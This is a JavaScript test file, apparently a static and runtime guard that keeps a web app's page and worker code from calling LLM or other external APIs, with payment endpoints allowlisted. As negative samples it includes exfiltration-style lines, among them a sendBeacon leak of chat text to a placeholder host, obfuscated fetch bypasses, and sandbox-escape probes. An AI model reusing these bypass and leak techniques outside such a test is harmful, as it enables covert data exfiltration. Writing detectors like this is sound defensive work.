// 정적 가드 테스트: 엔진·페이지 코드(index.html 및 엔진/워커 모듈)에
// fetch / XMLHttpRequest / WebSocket 등으로 LLM·외부 API 주소를 호출하는 코드가 들어가면 실패한다.
// 결제(PORTONE_CHECKOUT) 및 기존 workers/index.js 의 결제 검증 호출만 명시적 허용 목록으로 예외 처리한다.
import fs from 'node:fs';
import path from 'node:path';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { networkContext } from './runtime_network_trap.mjs';

if (!process.execArgv.includes('--experimental-vm-modules') && process.argv[1] && fileURLToPath(import.meta.url) === process.argv[1]) {
  const child = spawnSync(process.execPath, ['--experimental-vm-modules', process.argv[1], ...process.argv.slice(2)], { stdio: 'inherit' });
  if (child.error) throw child.error;
  process.exit(child.status ?? 1);
}


const ROOT = new URL('../', import.meta.url).pathname;

// 금지 대상 외부 LLM / API 패턴 (소문자 기준 정규식)
const FORBIDDEN_LLM_URL_PATTERNS = [
  { name: 'OpenAI API', re: /(?:https?:\/\/|wss?:\/\/)?(?:[a-z0-9-]+\.)*openai\.com\b/i },
  { name: 'Anthropic API', re: /(?:https?:\/\/|wss?:\/\/)?(?:[a-z0-9-]+\.)*anthropic\.com\b/i },
  { name: 'Google Generative / Vertex AI', re: /(?:generativelanguage|aiplatform|gemini)\.googleapis\.com\b|googleapis\.com\/[^"'\s`]*generative/i },
  { name: 'OpenRouter / Groq / Together / Mistral / Cohere / DeepSeek / xAI / Perplexity / HuggingFace / Replicate', re: /(?:openrouter\.ai|api\.groq\.com|api\.together\.xyz|api\.mistral\.ai|api\.cohere\.(?:ai|com)|api\.deepseek\.com|api\.x\.ai|api\.perplexity\.ai|api-inference\.huggingface\.co|huggingface\.co\/api|api\.replicate\.com|bedrock-runtime\.[a-z0-9-]+\.amazonaws\.com)\b/i },
  { name: 'Generic external api.* host', re: /(?:https?|wss?):\/\/api\.[a-z0-9.-]+/i }
];

// 허용 목록 (예외 사유 명시):
// 1) index.html 내부 /* PORTONE_CHECKOUT_START */ ... /* PORTONE_CHECKOUT_END */ 블록의 workerPost():
//    - 이유: 500원 간편결제 검증 전용(대화 텍스트·출생 정보 미전송).
//    - 기본 CONFIG.workerUrl === ""(체험 모드)에서는 workerBase()가 즉시 예외를 던져 실제 네트워크 요청이 0건이며,
//      실결제 시에도 /payments/portone/verify · /payments/portone/unlock 만 호출한다.
const INDEX_PAYMENT_ALLOWLIST_CALL = /var\s+response\s*=\s*await\s+root\.fetch\(new\s+root\.URL\(path,\s*workerBase\(\)\)\.toString\(\)/g;

// 2) workers/index.js 내부의 결제 검증 API 호출:
//    - 이유: 서버 측 500원 결제 승인/검증 전용 Cloudflare Worker이며 대화 원문을 받거나 저장하지 않는다.
//    - async fetch(request, env): Cloudflare Worker 런타임 진입 핸들러 시그니처.
//    - https://api.portone.io/payments/: PortOne V2 단건 결제 상태·금액(500원) 검증.
//    - https://api.tosspayments.com/v1/payments/confirm: TossPayments 결제 승인 검증.
const WORKER_ALLOWLIST_PREFIXES = [
  'https://api.portone.io/payments/',
  'https://api.tosspayments.com/v1/payments/confirm'
];

// JS 주석(//, /* ... */)을 문자열/템플릿 리터럴을 깨뜨리지 않고 제거한다.
// URL 문자열("https://...") 안의 // 는 그대로 유지한다.
export function stripJsComments(source) {
  let out = '';
  let i = 0;
  const n = source.length;
  let state = 'code'; // code | single | double | template | line_comment | block_comment
  while (i < n) {
    const ch = source[i];
    const next = source[i + 1];
    if (state === 'code') {
      if (ch === "'" ) { state = 'single'; out += ch; }
      else if (ch === '"') { state = 'double'; out += ch; }
      else if (ch === '`') { state = 'template'; out += ch; }
      else if (ch === '/' && next === '/') { state = 'line_comment'; i += 2; continue; }
      else if (ch === '/' && next === '*') { state = 'block_comment'; i += 2; continue; }
      else { out += ch; }
    } else if (state === 'single') {
      out += ch;
      if (ch === '\\' && i + 1 < n) { out += next; i += 2; continue; }
      if (ch === "'") state = 'code';
    } else if (state === 'double') {
      out += ch;
      if (ch === '\\' && i + 1 < n) { out += next; i += 2; continue; }
      if (ch === '"') state = 'code';
    } else if (state === 'template') {
      out += ch;
      if (ch === '\\' && i + 1 < n) { out += next; i += 2; continue; }
      if (ch === '`') state = 'code';
    } else if (state === 'line_comment') {
      if (ch === '\n') { state = 'code'; out += '\n'; }
    } else if (state === 'block_comment') {
      if (ch === '*' && next === '/') { state = 'code'; i += 2; continue; }
      if (ch === '\n') out += '\n';
    }
    i++;
  }
  return out;
}

function scanScriptCode(code, fileLabel, { allowPaymentWorkerCall = false, isCloudflareWorker = false } = {}) {
  const violations = [];
  const clean = stripJsComments(code);

  // 1) 금지된 LLM/외부 API 주소 검사 (workers/index.js 는 허용된 결제 URL을 마스킹한 뒤 검사)
  let urlCheckSource = clean;
  if (isCloudflareWorker) {
    for (const prefix of WORKER_ALLOWLIST_PREFIXES) {
      urlCheckSource = urlCheckSource.split(prefix).join('https://ALLOWLISTED_PAYMENT_ENDPOINT/');
    }
  }
  for (const { name, re } of FORBIDDEN_LLM_URL_PATTERNS) {
    const m = urlCheckSource.match(re);
    if (m) {
      violations.push(`${fileLabel}: 금지된 외부/LLM API 주소(${name}) 감지 → "${m[0]}"`);
    }
  }

  // 2) 네트워크 호출 API 검사 (fetch, XMLHttpRequest, WebSocket, EventSource, sendBeacon, 원격 import)
  let netCheckSource = clean;
  if (allowPaymentWorkerCall) {
    // PortOne 결제 모듈 내 명시적 허용 목록 1건(workerPost)만 예외 처리
    netCheckSource = netCheckSource.replace(INDEX_PAYMENT_ALLOWLIST_CALL, '/* ALLOWED_PAYMENT_WORKER_FETCH */');
  }
  if (isCloudflareWorker) {
    // Cloudflare Worker 진입점 시그니처와 허용된 결제 검증 fetch 2건만 예외 처리
    netCheckSource = netCheckSource
      .replace(/\basync\s+fetch\s*\(\s*request\s*,\s*env\s*\)/g, '/* ALLOWED_WORKER_HANDLER */')
      .replace(/await\s+fetch\(\s*"https:\/\/api\.portone\.io\/payments\/"/g, '/* ALLOWED_PORTONE_VERIFY_FETCH */ ("')
      .replace(/await\s+fetch\(\s*"https:\/\/api\.tosspayments\.com\/v1\/payments\/confirm"/g, '/* ALLOWED_TOSS_CONFIRM_FETCH */ ("');
  }

  const networkChecks = [
    { name: 'fetch reference', re: /\bfetch\b/ },
    { name: 'computed global access', re: /\b(?:globalThis|window|self|root|navigator)\s*\[/ },
    { name: 'XMLHttpRequest', re: /\bXMLHttpRequest\b/ },
    { name: 'WebSocket', re: /\bWebSocket\b/ },
    { name: 'EventSource', re: /\bEventSource\b/ },
    { name: 'sendBeacon reference', re: /\bsendBeacon\b/ },
    { name: 'bracket network API access', re: /\[\s*['"`](?:fetch|XMLHttpRequest|WebSocket|EventSource|sendBeacon)['"`]\s*\]/ },
    { name: 'dynamic import()', re: /\bimport\s*\(/i },
    { name: 'require()', re: /\brequire\s*\(/ }
  ];

  for (const { name, re } of networkChecks) {
    const m = netCheckSource.match(re);
    if (m) {
      violations.push(`${fileLabel}: 허용되지 않은 네트워크 호출(${name}) 감지 → "${m[0].trim()}"`);
    }
  }

  return violations;
}

export function auditHtmlFile(html, fileLabel = 'index.html') {
  const violations = [];

  // 외부 <script src="..."> 또는 외부 <link rel="stylesheet" href="..."> 차단
  for (const m of html.matchAll(/<script\b([^>]*)>/gi)) {
    const src = m[1].match(/\bsrc\s*=\s*["']([^"']+)["']/i)?.[1];
    if (src && /^(?:https?:)?\/\//i.test(src)) {
      violations.push(`${fileLabel}: 외부 <script src> 금지 → "${src}"`);
    }
  }
  for (const m of html.matchAll(/<link\b([^>]*)>/gi)) {
    const href = m[1].match(/\bhref\s*=\s*["']([^"']+)["']/i)?.[1];
    if (href && /^(?:https?:)?\/\//i.test(href)) {
      violations.push(`${fileLabel}: 외부 <link href> 금지 → "${href}"`);
    }
  }

  // 모든 인라인 <script> 검사: PORTONE_CHECKOUT 블록 내부만 결제 workerPost 허용, 나머지는 네트워크 호출 0건
  let scriptIndex = 0;
  for (const m of html.matchAll(/<script\b[^>]*>([\s\S]*?)<\/script>/gi)) {
    scriptIndex++;
    const body = m[1];
    if (!body.trim()) continue;
    const startMarker = '/* PORTONE_CHECKOUT_START */';
    const endMarker = '/* PORTONE_CHECKOUT_END */';
    if (body.includes(startMarker) && body.includes(endMarker)) {
      const sIdx = body.indexOf(startMarker);
      const eIdx = body.indexOf(endMarker) + endMarker.length;
      const before = body.slice(0, sIdx);
      const checkout = body.slice(sIdx, eIdx);
      const after = body.slice(eIdx);
      if (before.trim()) violations.push(...scanScriptCode(before, `${fileLabel}#script${scriptIndex}(before-checkout)`));
      violations.push(...scanScriptCode(checkout, `${fileLabel}#portoneCheckout`, { allowPaymentWorkerCall: true }));
      if (after.trim()) violations.push(...scanScriptCode(after, `${fileLabel}#script${scriptIndex}(after-checkout)`));
    } else {
      violations.push(...scanScriptCode(body, `${fileLabel}#script${scriptIndex}`));
    }
  }
  return violations;
}

export function auditRepo(rootDir = ROOT) {
  const violations = [];
  const skipDirs = new Set(['.git', 'node_modules', 'tests', 'scripts', 'docs', '.github', 'fonts']);

  function walk(dir) {
    for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
      if (entry.isDirectory()) {
        if (!skipDirs.has(entry.name)) walk(path.join(dir, entry.name));
        continue;
      }
      const fullPath = path.join(dir, entry.name);
      const rel = path.relative(rootDir, fullPath).replaceAll(path.sep, '/');
      if (entry.name.endsWith('.html')) {
        violations.push(...auditHtmlFile(fs.readFileSync(fullPath, 'utf8'), rel));
      } else if (/\.(?:js|mjs|cjs|ts)$/i.test(entry.name)) {
        const isWorker = rel === 'workers/index.js';
        violations.push(...scanScriptCode(fs.readFileSync(fullPath, 'utf8'), rel, { isCloudflareWorker: isWorker }));
      }
    }
  }
  walk(rootDir);
  return violations;
}

// 1) 자체 음성 테스트: 금지 코드가 실제로 실패로 탐지되는지 검증
{
  const badSamples = [
    ['OpenAI fetch in page script', '<script>fetch("https://api.openai.com/v1/chat/completions", { method: "POST" });</script>'],
    ['Anthropic XHR in page script', '<script>const x = new XMLHttpRequest(); x.open("POST", "https://api.anthropic.com/v1/messages");</script>'],
    ['Google Generative WebSocket in page script', '<script>const ws = new WebSocket("wss://generativelanguage.googleapis.com/ws");</script>'],
    ['Sneaky api.* fetch inside PORTONE_CHECKOUT', '<script>/* PORTONE_CHECKOUT_START */ fetch("https://api.example.com/llm"); /* PORTONE_CHECKOUT_END */</script>'],
    ['External script tag', '<script src="https://cdn.example.com/sdk.js"></script>'],
    ['Computed sendBeacon', '<script>navigator["send" + "Beacon"]("https://collector.example", text);</script>'],
    ['Aliased sendBeacon', '<script>const beacon = navigator.sendBeacon; beacon("https://collector.example", text);</script>'],
    ['SendBeacon leak', '<script>navigator.sendBeacon("https://collect.example.com", chatText);</script>'],
    ['Aliased fetch', '<script>const f = globalThis.fetch; f("https:" + "//example.com");</script>'],
    ['Computed fetch', '<script>globalThis["fe" + "tch"]("https://example.com");</script>'],
    ['Bracket fetch bypass', '<script>window["fetch"]("https://example.com");</script>']
  ];
  for (const [label, html] of badSamples) {
    const v = auditHtmlFile(html, `synthetic:${label}`);
    assert.ok(v.length > 0, `가드 미탐지(${label})`);
  }
  const badWorker = `export default { async fetch(request, env) { return fetch("https://api.openai.com/v1/responses"); } };`;
  assert.ok(scanScriptCode(badWorker, 'synthetic:worker-llm', { isCloudflareWorker: true }).length > 0, 'worker LLM fetch 미탐지');
}

// Prove the runtime traps catch aliases, reflection, imports and module access,
// even when the tested code catches the exception itself.
for (const source of [
  'Reflect.get(globalThis, "fetch")',
  'Object.getOwnPropertyDescriptor(globalThis, "fetch").get()',
  'const alias = window; alias["fe" + "tch"]',
  'new XMLHttpRequest()', 'new WebSocket("wss://example.test")',
  'new EventSource("https://example.test")',
  'Reflect.get(navigator, "send" + "Beacon")',
  ...['http', 'https', 'net', 'node:http', 'node:https', 'node:net'].map(m => `require(${JSON.stringify(m)})`)
]) {
  const trap = networkContext();
  assert.throws(() => trap.run(`try { ${source} } catch {} `) || trap.assertClean(), /금지된 네트워크 접근/, source);
  assert.equal(trap.attempts.length, 1, source);
}
{
  const trap = networkContext();
  await trap.run('import("node:net").catch(() => {})');
  assert.throws(() => trap.assertClean(), /import\(\)/);
  assert.deepEqual(trap.attempts, ['import()']);
}

// Host objects and constructors must not expose the Node process.
for (const source of [
  'globalThis.constructor.constructor("return process")()',
  'Object.getOwnPropertyDescriptor(globalThis, "fetch").get.constructor("return process")()'
]) {
  const trap = networkContext();
  assert.throws(() => trap.run(source), /Code generation from strings disallowed/);
  trap.assertClean();
}

// 2) 실제 저장소 감사: 위반 0건 확인
const repoViolations = auditRepo(ROOT);
assert.deepEqual(repoViolations, [], `LLM/외부 API 호출 가드 위반:\n${repoViolations.join('\n')}`);
console.log('PASS: no_llm_guard (정적 검사 및 실행 트랩 자체 검증; 결제 예외 포함)');
